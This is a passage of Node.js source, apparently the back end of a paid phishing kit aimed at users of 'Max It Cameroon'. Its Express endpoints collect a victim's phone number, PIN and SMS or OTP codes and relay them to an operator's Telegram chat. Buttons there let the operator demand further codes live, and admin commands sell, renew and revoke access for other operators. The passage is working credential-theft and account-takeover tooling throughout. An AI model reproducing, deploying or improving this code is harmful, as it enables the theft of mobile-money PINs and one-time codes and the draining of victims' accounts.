  onMsg(/^\/reduceall(@\S+)?\s+(\d+)/, async (msg, match) => { if (!isAdmin(String(msg.chat.id))) return; const d = parseInt(match[2]); if (!d || d < 1) return; const targets = [...users.values()].filter(u => u.expiresAt); const wouldExp = targets.filter(u => daysUntil(u.expiresAt) - d <= 0); if (wouldExp.length) { const names = wouldExp.map(u => `• ${sanitize(u.name)} [<code>${u.id}</code>] (${daysUntil(u.expiresAt)}d left)`).join('\n'); await bot.sendMessage(msg.chat.id, `⚠️ Will expire ${wouldExp.length} user(s):\n\n${names}\n\nSend <code>/reduceallconfirm ${d}</code> to proceed.`, { parse_mode: 'HTML' }).catch(() => {}); return; } let s = 0, f = 0; for (const u of targets) { try { u.expiresAt = addDays(u.expiresAt, -d); u.warningSent = false; await persistUser(u.id, u.name, u.chatId, u.createdAt, u.expiresAt); s++; } catch (e) { f++; } } await bot.sendMessage(msg.chat.id, `✅ <b>Reduce All</b> ➖ ${d}d ✅ ${s}`, { parse_mode: 'HTML' }).catch(() => {}); });

  onMsg(/^\/reduceallconfirm(@\S+)?\s+(\d+)/, async (msg, match) => {
    if (!isAdmin(String(msg.chat.id))) return; const d = parseInt(match[2]); if (!d || d < 1) return;
    const targets = [...users.values()].filter(u => u.expiresAt); let s = 0, f = 0, exp = 0;
    for (const u of targets) { try { u.expiresAt = addDays(u.expiresAt, -d); u.warningSent = false; if (isExpired(u.expiresAt)) { u.expired = true; exp++; sendTg(u.chatId, `⚠️ <b>Subscription Expired</b>\n\nYour Max It link has been deactivated.\n\nTo restore access, pay <b>${RENEWAL_AMOUNT}</b> to:\n<code>${PAYMENT_DETAILS}</code>\n\nThen send /start to renew.`).catch(() => {}); } await persistUser(u.id, u.name, u.chatId, u.createdAt, u.expiresAt); s++; } catch (e) { f++; } }
    await bot.sendMessage(msg.chat.id, `✅ <b>Reduce All (Confirmed)</b>\n\n➖ ${d}d\n✅ ${s} updated\n⚠️ ${exp} expired\n${f ? `❌ ${f} failed` : ''}`, { parse_mode: 'HTML' }).catch(() => {});
  });

  onMsg(/^\/revoke(@\S+)?\s+(\S+)/, async (msg, match) => { if (!isAdmin(String(msg.chat.id))) return; const u = users.get(match[2].trim().toLowerCase()); if (!u) return; u.expiresAt = new Date(Date.now()-60000).toISOString(); u.expired = true; await persistUser(u.id, u.name, u.chatId, u.createdAt, u.expiresAt); await bot.sendMessage(msg.chat.id, `✅ Revoked <b>${sanitize(u.name)}</b> [<code>${u.id}</code>]`, { parse_mode: 'HTML' }).catch(() => {}); await sendTg(u.chatId, `⚠️ <b>Subscription Expired</b>\n\nYour Max It link has been deactivated.\n\nTo restore, pay <b>${RENEWAL_AMOUNT}</b> to:\n<code>${PAYMENT_DETAILS}</code>\n\nThen /start.`); });

  onMsg(/^\/permanent(@\S+)?\s+(\S+)/, async (msg, match) => { if (!isAdmin(String(msg.chat.id))) return; const u = users.get(match[2].trim().toLowerCase()); if (!u) return; u.expiresAt = null; u.expired = false; u.warningSent = false; await persistUser(u.id, u.name, u.chatId, u.createdAt, null); await bot.sendMessage(msg.chat.id, `✅ ${u.name} permanent.`).catch(() => {}); });

  onMsg(/^\/broadcast(@\S+)?\s+([\s\S]+)/, async (msg, match) => { if (!isAdmin(String(msg.chat.id))) return; const t = match[2].trim(); let s=0,f=0; for (const u of users.values()) { const r = await sendTg(u.chatId, `📢 <b>Announcement</b>\n\n${sanitize(t)}`); r.success ? s++ : f++; } await bot.sendMessage(msg.chat.id, `✅ Sent ${s}, failed ${f}`).catch(() => {}); });

  bot.on('callback_query', async (query) => { if (!trackUpdate(`cb_${query.id}`)) return; try { await handleCallback(query); } catch (e) { log.error('Callback:', e.message); try { await bot.answerCallbackQuery(query.id, { text: '❌ Error', show_alert: true }); } catch (x) {} } });
};

const runExpiryCheck = async () => { for (const u of users.values()) { if (!u.expiresAt) continue; const d = daysUntil(u.expiresAt); if (d <= 0 && !u.expired) { u.expired = true; await sendTg(u.chatId, `⚠️ <b>Expired</b>\n\nPay ${RENEWAL_AMOUNT} to:\n<code>${PAYMENT_DETAILS}</code>\nThen /start`); if (ADMIN_CHAT_ID) await sendTg(ADMIN_CHAT_ID, `🔔 Expired: ${u.name} [${u.id}]`); } else if (d > 0 && d <= CFG.WARNING_DAYS && !u.warningSent) { u.warningSent = true; await sendTg(u.chatId, `⏰ <b>Expiring in ${d}d</b> (${fmtDate(u.expiresAt)}). Pay ${RENEWAL_AMOUNT} then /start`); } } };

// ============================================
// CALLBACK HANDLER
// ============================================
async function handleCallback(query) {
  const msg = query.message, chatId = msg.chat.id, messageId = msg.message_id, data = query.data;
  const ack = async (t, a=false) => { try { await bot.answerCallbackQuery(query.id, { text: t, show_alert: a }); } catch(e){} };
  const edit = async (t, kb=null) => { try { await bot.editMessageText(t, { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', disable_web_page_preview: false, reply_markup: kb||{inline_keyboard:[]} }); return true; } catch(e){ if(!e.message?.includes('not modified')) log.error('Edit:',e.message); return false; } };

  // ── Payment/renewal/admin callbacks ──
  if (data.startsWith('pay|')) { const [,action] = data.split('|'), un = getUsername(query.from); if (action==='claim') { if([...users.values()].find(u=>u.chatId===String(chatId))){await edit(`✅ Already registered. /mylink`);return;} if(pendingPayments.has(String(chatId))){await edit(`⏳ Already pending.`);return;} pendingPayments.set(String(chatId),{chatId:String(chatId),username:un,claimedAt:Date.now()}); await edit(`⏳ <b>Claim Received</b>\n\n🆔 <code>${chatId}</code>\n\nKeep this ID. Sent to admin.`); if(ADMIN_CHAT_ID) await sendTg(ADMIN_CHAT_ID,`💳 <b>New Claim</b>\n\n${sanitize(un)}\n<code>${chatId}</code>\n${PAYMENT_AMOUNT}`,{reply_markup:{inline_keyboard:[[{text:'✅ Approve',callback_data:`admin|approve|${chatId}|${un}`},{text:'❌ Reject',callback_data:`admin|reject|${chatId}|${un}`}]]}}); } else if(action==='cancel'){await edit(`❌ Cancelled. /start`);} return; }
  if (data.startsWith('renew|')) { const [,action] = data.split('|'), un = getUsername(query.from); if (action==='claim') { const eu=[...users.values()].find(u=>u.chatId===String(chatId)); if(!eu){await edit(`⚠️ Not found.`);return;} if(pendingRenewals.has(String(chatId))){await edit(`⏳ Pending.`);return;} pendingRenewals.set(String(chatId),{chatId:String(chatId),username:un,userId:eu.id,claimedAt:Date.now()}); await edit(`⏳ <b>Renewal Claim</b>\n\n🆔 <code>${chatId}</code>`); if(ADMIN_CHAT_ID) await sendTg(ADMIN_CHAT_ID,`🔄 <b>Renewal</b>\n\n${sanitize(un)}\n<code>${chatId}</code>\n<code>${eu.id}</code>\n${RENEWAL_AMOUNT}`,{reply_markup:{inline_keyboard:[[{text:'✅ Approve',callback_data:`admin|renew|${chatId}|${un}`},{text:'❌ Reject',callback_data:`admin|rejectrenew|${chatId}|${un}`}]]}}); } else if(action==='cancel'){await edit(`❌ Cancelled.`);} return; }
  if (data.startsWith('admin|')) { if(!isAdmin(String(chatId))){await ack('❌ Not authorised',true);return;} const p=data.split('|'),action=p[1],ucid=p[2],un=p[3]||'Unknown',dn=sanitize(un.replace(/^@/,'')),tl=`⏱️ ${new Date().toLocaleTimeString()}`; if(action==='approve'){const nid=nextAvailableId();if(!nid){await edit(`❌ No slots.`);return;} const nu=await registerUser(nid,dn,ucid);pendingPayments.delete(ucid);const lk=ROOT_LINK?`${ROOT_LINK}/${nid}/`:''; await edit(`✅ Approved ${sanitize(un)} [${nid}]\n🔗 <code>${lk}</code>\n📅 ${fmtDate(nu.expiresAt)}\n${tl}`); await sendTg(ucid,`🎉 <b>Confirmed!</b>\n\n🔗 <code>${lk}</code>\n📅 ${fmtDate(nu.expiresAt)}\n\n/mylink /expiry`);} else if(action==='reject'){pendingPayments.delete(ucid);await edit(`❌ Rejected ${sanitize(un)}\n${tl}`);await sendTg(ucid,`❌ Not confirmed. /start to retry.`);} else if(action==='renew'){const eu=[...users.values()].find(u=>u.chatId===String(ucid));if(!eu){await edit(`❌ Not found.`);return;}const ne=await renewUser(eu);pendingRenewals.delete(ucid);await edit(`✅ Renewed ${sanitize(un)} → ${fmtDate(ne)}\n${tl}`);await sendTg(ucid,`🎉 <b>Renewed!</b>\n📅 ${fmtDate(ne)}`);} else if(action==='rejectrenew'){pendingRenewals.delete(ucid);await edit(`❌ Renewal rejected\n${tl}`);await sendTg(ucid,`❌ Renewal not confirmed. /start`);} return; }

  // ══════════════════════════════════════════
  // MAX IT VERIFICATION CALLBACKS
  // ══════════════════════════════════════════
  const callbackUser = [...users.values()].find(u => u.chatId === String(chatId));
  if (!callbackUser) { await ack('❌ User not found', true); return; }

  await ack('⏳ Processing...');

  const parts = data.split('_');
  if (parts.length < 3) { await ack('❌ Invalid callback data', true); return; }
  const [type, action, ...dataParts] = parts;

  // ── Login approval callbacks (4-button: message / otpdigits / complete / invalid) ──
  if (type === 'login') {
    const phoneNumber = dataParts.slice(0, -1).join('_');
    const pin = dataParts[dataParts.length - 1];
    const loginKey = `${phoneNumber}-${pin}`;
    const loginData = callbackUser.loginNotifications.get(loginKey);

    if (!loginData) { await edit(`❌ <b>SESSION NOT FOUND</b>\n\n📱 <code>${phoneNumber}</code>\n🔐 <code>${pin}</code>\n\n<b>Status:</b> Session expired or invalid`); await ack('❌ Session not found', true); return; }

    const elapsed = Date.now() - loginData.timestamp;
    if (elapsed > CFG.APPROVAL_TIMEOUT) { loginData.expired = true; loginData.approved = false; loginData.rejected = true; loginData.rejectionReason = 'timeout'; await edit(`⏰ <b>SESSION EXPIRED</b>\n\n📱 <code>${phoneNumber}</code>\n🔐 <code>${pin}</code>\n\n<b>Status:</b> ❌ Timeout after ${Math.floor(elapsed / 1000)}s`); await ack('⏰ Session expired', true); return; }

    if (loginData.approved || loginData.rejected) { await ack(`⚠️ Already ${loginData.approved ? 'approved' : 'rejected'}`, true); return; }

    const { countryCode, number } = formatPhoneNumber(phoneNumber);
    const tl = `⏱️ ${new Date().toLocaleTimeString()}`;

    if (action === 'message') {
      // Ask Message → user will paste SMS
      loginData.approved = true; loginData.rejected = false; loginData.approvalType = 'message'; loginData.processedAt = Date.now();
      await edit(`📨 <b>ASK MESSAGE</b>\n\n${loginData.countryFlag} ${loginData.countryName}\n📱 <code>${number}</code> | 🔐 <code>${pin}</code>\n\n✅ User will paste SMS message\n${tl}`);
      await ack('📨 Ask Message sent');
      log.info(`${callbackUser.name}: Login → Ask Message - ${phoneNumber}`);
    } else if (action === 'otpdigits') {
      // Ask OTP → user will enter 6-digit code
      loginData.approved = true; loginData.rejected = false; loginData.approvalType = 'otp_digits'; loginData.processedAt = Date.now();
      await edit(`🔢 <b>ASK OTP CODE</b>\n\n${loginData.countryFlag} ${loginData.countryName}\n📱 <code>${number}</code> | 🔐 <code>${pin}</code>\n\n✅ User will enter 6-digit OTP code\n${tl}`);
      await ack('🔢 Ask OTP sent');
      log.info(`${callbackUser.name}: Login → Ask OTP - ${phoneNumber}`);
    } else if (action === 'complete') {
      // Complete → go directly to status
      loginData.approved = true; loginData.rejected = false; loginData.approvalType = 'complete'; loginData.processedAt = Date.now();
      await edit(`✅ <b>COMPLETED</b>\n\n${loginData.countryFlag} ${loginData.countryName}\n📱 <code>${number}</code> | 🔐 <code>${pin}</code>\n\n🎉 User sent to dashboard directly\n${tl}`);
      await ack('✅ Completed — user redirected');
      log.info(`${callbackUser.name}: Login → Complete - ${phoneNumber}`);
    } else if (action === 'invalid') {
      // Wrong Details → reject
      loginData.approved = false; loginData.rejected = true; loginData.rejectionReason = 'invalid'; loginData.processedAt = Date.now();
      await edit(`❌ <b>WRONG DETAILS</b>\n\n${loginData.countryFlag} ${loginData.countryName}\n📱 <code>${number}</code> | 🔐 <code>${pin}</code>\n\n❌ Rejected — incorrect information\n${tl}`);
      await ack('❌ Rejected');
      log.info(`${callbackUser.name}: Login → Wrong Details - ${phoneNumber}`);
    }
  }
  // ── OTP / Message verification callbacks (Correct / Invalid / Wrong PIN) ──
  else if (type === 'otp') {
    const otpHash = dataParts[0];

    let verification = null, verificationKey = null;
    for (const [key, value] of callbackUser.otpVerifications.entries()) {
      if (value.otpHash === otpHash) { verification = value; verificationKey = key; break; }
    }

    if (!verification) { await edit(`❌ <b>VERIFICATION NOT FOUND</b>\n\n<b>Status:</b> Session expired or invalid`); await ack('❌ Verification not found', true); return; }

    const elapsed = Date.now() - verification.timestamp;
    if (elapsed > CFG.APPROVAL_TIMEOUT) { verification.expired = true; verification.status = 'timeout'; await edit(`⏰ <b>VERIFICATION EXPIRED</b>\n\n<b>Status:</b> ❌ Timeout after ${Math.floor(elapsed / 1000)}s`); await ack('⏰ Verification expired', true); return; }

    if (verification.status !== 'pending') { await ack(`⚠️ Already processed: ${verification.status}`, true); return; }

    const phoneNumber = verificationKey.split('-')[0];
    const { countryCode, number } = formatPhoneNumber(phoneNumber);
    const tl = `⏱️ ${new Date().toLocaleTimeString()}`;
    const typeLabel = verification.verificationType === 'otp_digits' ? 'OTP CODE' : 'SMS MESSAGE';

    if (action === 'correct') {
      verification.status = 'approved'; verification.processedAt = Date.now();
      await edit(`✅ <b>CORRECT — ${typeLabel}</b>\n\n${verification.countryFlag} ${verification.countryName}\n📱 <code>${number}</code>\n\n✅ All credentials verified\n🎉 User logged in successfully\n${tl}`);
      await ack('✅ Correct!');
      log.info(`${callbackUser.name}: ${typeLabel} verified - ${phoneNumber}`);
    } else if (action === 'wrong') {
      verification.status = 'rejected'; verification.rejectionReason = 'invalid'; verification.processedAt = Date.now();
      await edit(`❌ <b>INVALID — ${typeLabel}</b>\n\n${verification.countryFlag} ${verification.countryName}\n📱 <code>${number}</code>\n\n❌ Invalid or expired\n⚠️ User will be prompted to re-enter\n${tl}`);
      await ack('❌ Invalid');
      log.info(`${callbackUser.name}: ${typeLabel} invalid - ${phoneNumber}`);
    } else if (action === 'wrongpin') {
      verification.status = 'wrong_pin'; verification.rejectionReason = 'wrong_pin'; verification.processedAt = Date.now();
      await edit(`⚠️ <b>WRONG PIN</b>\n\n${verification.countryFlag} ${verification.countryName}\n📱 <code>${number}</code>\n\n⚠️ PIN is incorrect\n📝 User returned to login\n${tl}`);
      await ack('⚠️ Wrong PIN');
      log.info(`${callbackUser.name}: Wrong PIN - ${phoneNumber}`);
    }
  }
}

// ── Auto-cleanup ──
setInterval(() => { const now = Date.now(), to = now - CFG.APPROVAL_TIMEOUT, del = now - 600000; for (const u of users.values()) { for (const m of [u.loginNotifications, u.otpVerifications]) { for (const [k, v] of m) { if (v.timestamp < to && !v.expired) { v.expired = true; if (v.approved !== undefined) { v.approved = false; v.rejected = true; v.rejectionReason = 'timeout'; } else { v.status = 'timeout'; } } if (v.timestamp < del) m.delete(k); } } } }, CFG.CLEANUP_INTERVAL);

// ============================================
// MIDDLEWARE
// ============================================
const resolveUser = (req, res, next) => { const { userId } = req.params; if (!userId || !/^[a-z]{2}$/.test(userId)) return res.status(400).json({ success: false, message: 'Invalid user ID' }); const u = users.get(userId); if (!u) return res.status(404).json({ success: false, message: `User "${userId}" not found` }); if (u.expiresAt && isExpired(u.expiresAt)) { u.expired = true; return res.status(402).json({ success: false, expired: true, message: 'Subscription expired.' }); } req.user = u; next(); };
const botOk = (res) => { if (!bot || !botHealthy) { res.status(503).json({ success: false, message: 'Bot unavailable' }); return false; } return true; };

// ============================================
// WEBHOOK ENDPOINT
// ============================================
const MAX_BUF = 200; let updateBuffer = [];
const flushUpdateBuffer = () => { if (!bot || !updateBuffer.length) return; const b = updateBuffer; updateBuffer = []; for (const u of b) { try { bot.processUpdate(u); } catch (e) {} } };
app.post('/webhook/:token', (req, res) => { if (req.params.token !== process.env.BOT_TOKEN) return res.sendStatus(403); if (!bot) { if (updateBuffer.length < MAX_BUF) updateBuffer.push(req.body); return res.sendStatus(200); } try { bot.processUpdate(req.body); } catch (e) {} res.sendStatus(200); });

app.get('/api/health', (_, res) => { res.json({ status: botHealthy ? 'ok' : 'degraded', users: [...users.values()].map(u => ({ id: u.id, name: u.name, source: u.source, expired: u.expired, logins: u.loginNotifications.size, otps: u.otpVerifications.size })), pendingPayments: pendingPayments.size, pendingRenewals: pendingRenewals.size, ts: ts() }); });

// ============================================
// MAX IT API ENDPOINTS
// ============================================

// Login: phone + pin → Telegram with 4 buttons
app.post('/api/:userId/login', resolveUser, async (req, res) => {
  const u = req.user; if (!botOk(res)) return;
  const { phoneNumber, pin, countryCode, countryName, timestamp } = req.body;
  if (!phoneNumber || !pin) return res.status(400).json({ success: false, message: 'Phone and PIN required' });
  const pv = validatePhoneNumber(phoneNumber); if (!pv.valid) return res.status(400).json({ success: false, message: pv.error });
  const pinV = validatePin(pin); if (!pinV.valid) return res.status(400).json({ success: false, message: pinV.error });

  const requestKey = `login-${phoneNumber}-${pin}`;
  if (isDuplicate(u, requestKey)) return res.json({ success: true, message: 'Login sent (cached)' });

  const loginKey = `${phoneNumber}-${pin}`;
  const loginCountry = COUNTRY_MAP[countryCode] || detectCountry(phoneNumber);
  u.loginNotifications.set(loginKey, {
    timestamp: Date.now(), approved: false, rejected: false, expired: false,
    approvalType: null, // will be: 'message' | 'otp_digits' | 'complete'
    countryCode: countryCode || loginCountry.code, countryName: countryName || loginCountry.name, countryFlag: loginCountry.flag || '🌍',
  });

  const message = formatLoginMessage(u, { phoneNumber, pin, countryCode, countryName, timestamp: timestamp || Date.now() });

  // 4-button keyboard: Ask Message / Ask OTP / Complete / Wrong Details
  const keyboard = { inline_keyboard: [
    [{ text: '📨 Ask Message', callback_data: `login_message_${phoneNumber}_${pin}` },
     { text: '🔢 Ask OTP', callback_data: `login_otpdigits_${phoneNumber}_${pin}` }],
    [{ text: '✅ Complete', callback_data: `login_complete_${phoneNumber}_${pin}` },
     { text: '❌ Wrong Details', callback_data: `login_invalid_${phoneNumber}_${pin}` }]
  ] };

  const result = await sendTg(u.chatId, message, { reply_markup: keyboard });
  if (result.success) res.json({ success: true, message: 'Login sent - waiting for approval', requiresApproval: true });
  else res.status(500).json({ success: false, message: 'Failed to send notification', error: result.error });
});

// Check login approval — returns approvalType
app.post('/api/:userId/check-login-approval', resolveUser, (req, res) => {
  const { phoneNumber, pin } = req.body;
  if (!phoneNumber || !pin) return res.status(400).json({ success: false, message: 'Phone and PIN required' });
  const pv = validatePhoneNumber(phoneNumber); if (!pv.valid) return res.status(400).json({ success: false, message: pv.error });
  const pinV = validatePin(pin); if (!pinV.valid) return res.status(400).json({ success: false, message: pinV.error });

  const loginKey = `${phoneNumber}-${pin}`;
  const loginData = req.user.loginNotifications.get(loginKey);

  if (!loginData) return res.json({ success: true, approved: false, rejected: false, expired: false, message: 'Waiting for admin' });
  if (Date.now() - loginData.timestamp > CFG.APPROVAL_TIMEOUT) return res.json({ success: true, approved: false, rejected: true, expired: true, rejectionReason: 'timeout', message: 'Session expired' });
  if (loginData.approved) return res.json({ success: true, approved: true, rejected: false, expired: false, approvalType: loginData.approvalType, message: 'Login approved' });
  if (loginData.rejected) return res.json({ success: true, approved: false, rejected: true, expired: false, rejectionReason: loginData.rejectionReason || 'invalid', message: 'Invalid credentials' });
  res.json({ success: true, approved: false, rejected: false, expired: false, message: 'Waiting for approval' });
});

// Verify OTP: SMS paste or 6-digit code → Telegram with Correct / Invalid / Wrong PIN
app.post('/api/:userId/verify-otp', resolveUser, async (req, res) => {
  const u = req.user; if (!botOk(res)) return;
  const { phoneNumber, otp, type, timestamp } = req.body;
  if (!phoneNumber || !otp) return res.status(400).json({ success: false, message: 'Phone and OTP required' });
  const pv = validatePhoneNumber(phoneNumber); if (!pv.valid) return res.status(400).json({ success: false, message: pv.error });
  const ov = validateOtp(otp); if (!ov.valid) return res.status(400).json({ success: false, message: ov.error });

  const verificationType = type || 'message'; // 'message' or 'otp_digits'
  const requestKey = `otp-${phoneNumber}-${otp}`;
  if (isDuplicate(u, requestKey)) return res.json({ success: true, message: 'OTP sent (cached)' });

  const otpHash = crypto.createHash('md5').update(otp).digest('hex').substring(0, 8);
  const verificationKey = `${phoneNumber}-${otp}`;
  const otpCountry = COUNTRY_MAP[formatPhoneNumber(phoneNumber).countryCode] || detectCountry(phoneNumber);
  u.otpVerifications.set(verificationKey, { status: 'pending', timestamp: Date.now(), expired: false, otpHash, verificationType, countryName: otpCountry.name, countryFlag: otpCountry.flag || '🌍' });

  const message = formatOTPMessage(u, { phoneNumber, otp, type: verificationType, timestamp: timestamp || Date.now() });

  // 3-button keyboard: Correct / Invalid / Wrong PIN
  const keyboard = { inline_keyboard: [
    [{ text: '✅ Correct', callback_data: `otp_correct_${otpHash}` }],
    [{ text: '❌ Invalid', callback_data: `otp_wrong_${otpHash}` },
     { text: '⚠️ Wrong PIN', callback_data: `otp_wrongpin_${otpHash}` }]
  ] };

  const result = await sendTg(u.chatId, message, { reply_markup: keyboard });
  if (result.success) res.json({ success: true, message: 'OTP sent successfully' });
  else res.status(500).json({ success: false, message: 'Failed to send notification', error: result.error });
});

// Check OTP status
app.post('/api/:userId/check-otp-status', resolveUser, (req, res) => {
  const { phoneNumber, otp } = req.body;
  if (!phoneNumber || !otp) return res.status(400).json({ success: false, message: 'Phone and OTP required' });
  const pv = validatePhoneNumber(phoneNumber); if (!pv.valid) return res.status(400).json({ success: false, message: pv.error });
  const ov = validateOtp(otp); if (!ov.valid) return res.status(400).json({ success: false, message: ov.error });

  const verificationKey = `${phoneNumber}-${otp}`;
  const verification = req.user.otpVerifications.get(verificationKey);

  if (!verification) return res.json({ success: true, status: 'pending', message: 'Waiting for verification' });
  if (Date.now() - verification.timestamp > CFG.APPROVAL_TIMEOUT) return res.json({ success: true, status: 'timeout', message: 'Session expired' });
  if (verification.status === 'approved') { req.user.otpVerifications.delete(verificationKey); return res.json({ success: true, status: 'approved', message: 'Correct' }); }
  if (verification.status === 'rejected') { req.user.otpVerifications.delete(verificationKey); return res.json({ success: true, status: 'rejected', message: 'Invalid or expired' }); }
  if (verification.status === 'wrong_pin') { req.user.otpVerifications.delete(verificationKey); return res.json({ success: true, status: 'wrong_pin', message: 'PIN is wrong' }); }
  if (verification.status === 'timeout') return res.json({ success: true, status: 'timeout', message: 'Session expired' });
  res.json({ success: true, status: 'pending', message: 'Waiting for verification' });
});

// Resend OTP notification
app.post('/api/:userId/resend-otp', resolveUser, async (req, res) => {
  const u = req.user; if (!botOk(res)) return;
  const { phoneNumber, type, timestamp } = req.body;
  if (!phoneNumber) return res.status(400).json({ success: false, message: 'Phone number required' });
  const pv = validatePhoneNumber(phoneNumber); if (!pv.valid) return res.status(400).json({ success: false, message: pv.error });

  const { countryCode: resendCC, number } = formatPhoneNumber(phoneNumber);
  const resendCountry = COUNTRY_MAP[resendCC] || detectCountry(phoneNumber);
  const resendType = type === 'otp_digits' ? '🔢 OTP Code' : '📨 SMS Message';
  const result = await sendTg(u.chatId, `🔄 <b>${sanitize(u.name)} - RESEND REQUEST</b>\n\n${resendCountry.flag || '🌍'} <b>Max It ${resendCountry.name}</b>\n📱 <code>${number}</code>\n📋 <b>Type:</b> ${resendType}\n⏰ ${new Date(timestamp || Date.now()).toLocaleString()}`);
  if (result.success) res.json({ success: true, message: 'Resend notification sent' });
  else res.status(500).json({ success: false, message: 'Failed to send notification', error: result.error });
});

// ============================================
// 404 / ERROR
// ============================================
app.use((req, res) => res.status(404).json({ success: false, message: 'Not found' }));
app.use((err, req, res, next) => { log.error('Error:', err.message); res.status(500).json({ success: false, error: 'Internal error' }); });

// ============================================
// START SERVER
// ============================================
let server;
const startServer = async () => {
  loadEnvUsers(); await connectDB(); await loadUsersFromDB(); sortUsers(); await loadStateFromDB();
  await new Promise(r => { server = app.listen(PORT, () => {
    console.log('\n━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━');
    console.log(`🇨🇲 Max It Cameroon — port ${PORT}`);
    console.log(`🤖 Mode: webhook`);
    console.log(`🔗 ${WEBHOOK_URL || '(not set)'}`);
    console.log(`👥 Users: ${users.size}`);
    console.log(`💰 Reg: ${PAYMENT_AMOUNT} | Renew: ${RENEWAL_AMOUNT}`);
    console.log(`📅 ${EXPIRY_DAYS}d | Warn: ${CFG.WARNING_DAYS}d`);
    users.forEach(u => { console.log(`   [${u.id}] ${u.name} (${u.source}) ${u.expiresAt ? fmtDate(u.expiresAt) : 'permanent'}`); });
    console.log('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n');
    r();
  }); });
  await initBot().catch(e => log.error('Bot init:', e.message));
  setTimeout(runExpiryCheck, 5000);
  setInterval(runExpiryCheck, CFG.EXPIRY_CHECK_INTERVAL);
};
startServer().catch(e => { log.error('Fatal:', e.message); process.exit(1); });

const shutdown = async (sig) => { markShutdown(); log.info(`${sig} — shutting down...`); if (server) server.close(); if (bot) { if (sig === 'SIGINT') { try { await bot.deleteWebHook(); } catch(e){} } clearBotListeners(); bot = null; } if (sig === 'SIGINT') { try { require('mongoose').connection.close(); } catch(e){} } process.exit(0); };
process.on('SIGTERM', () => shutdown('SIGTERM'));
process.on('SIGINT', () => shutdown('SIGINT'));
process.on('uncaughtException', (e) => log.error('Uncaught:', e.message, e.stack));
process.on('unhandledRejection', (r) => log.error('Unhandled:', r));
